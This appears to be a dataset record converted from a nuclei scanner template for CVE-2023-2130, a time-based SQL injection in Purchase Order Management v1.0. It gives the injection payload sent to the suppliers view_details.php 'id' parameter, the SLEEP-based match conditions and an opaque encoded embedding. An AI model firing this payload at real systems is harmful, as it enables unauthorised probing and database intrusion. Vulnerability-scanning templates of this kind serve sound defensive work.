# Slot: ded11a9a4e0af13a
## Domain
security/nuclei/critical

## Invariant
Purchase Order Management v1.0 - SQL Injection

## Context
tags: time-based-sqli, cve2023, cve, sqli, purchase-order-management-system, purchase_order_management_system_project, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2023/CVE-2023-2130.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/admin/suppliers/view_details.php?id=1'+AND+(SELECT+9687+FROM+(SELECT(SLEEP(6)))pnac)+AND+'ARHJ'='ARHJ"]

## Gate
- dsl part=body values=['duration>=6', 'status_code == 200', 'contains(header, "text/html")', 'contains(body, "Supplier Name")'] cond=and

## Embedding
7uP7/RLtCQMB+wgIEg0C9wf0CPj/Bvv16QQB+fvDEPEE8wD57vX7/g8R6Pz5BQwIBQgK/vQNFPkcDAMPDw/TFeYNB/z0Dvfy8BgNAAj9CPv3AwTx/Q37EigFBuQM/vgBCfz6f/MQ6vcGBeXWC//vCSLj/P0OBQgFCAQI/vz7Bh72CAr82gUICfn4A+rh9QHy8ysHBOL88xfrBd0LFgX4Av7p8jYCyvcRCv76AvUG/wAB/gESBAkFEQ764wYLAO/2+gEA//gMG/AnB/YJ9/4A6f/w/REDA+sUARgRCPQTDYcX8/Tf8gnuARAOG/bhBQEK8e358vr49gwGN/z0+w8D/+8N/u4NAgzk+gXuDgQMAQ8JAQP5Fwnx9AUBAxny+Pv+8Q3nIfrwI/EFCwzrAQEECQsKC/sPBw8N//375/Ab86IYChMB9vzq5ukBFgIE/wEM5Anw/wc5Jv8A/xULHPX9MgoMBggQ9ArkDvAIBe4G5/75+gD1+goKEPX6CAX2BAHm

## Metadata
- source: marked
- severity: critical
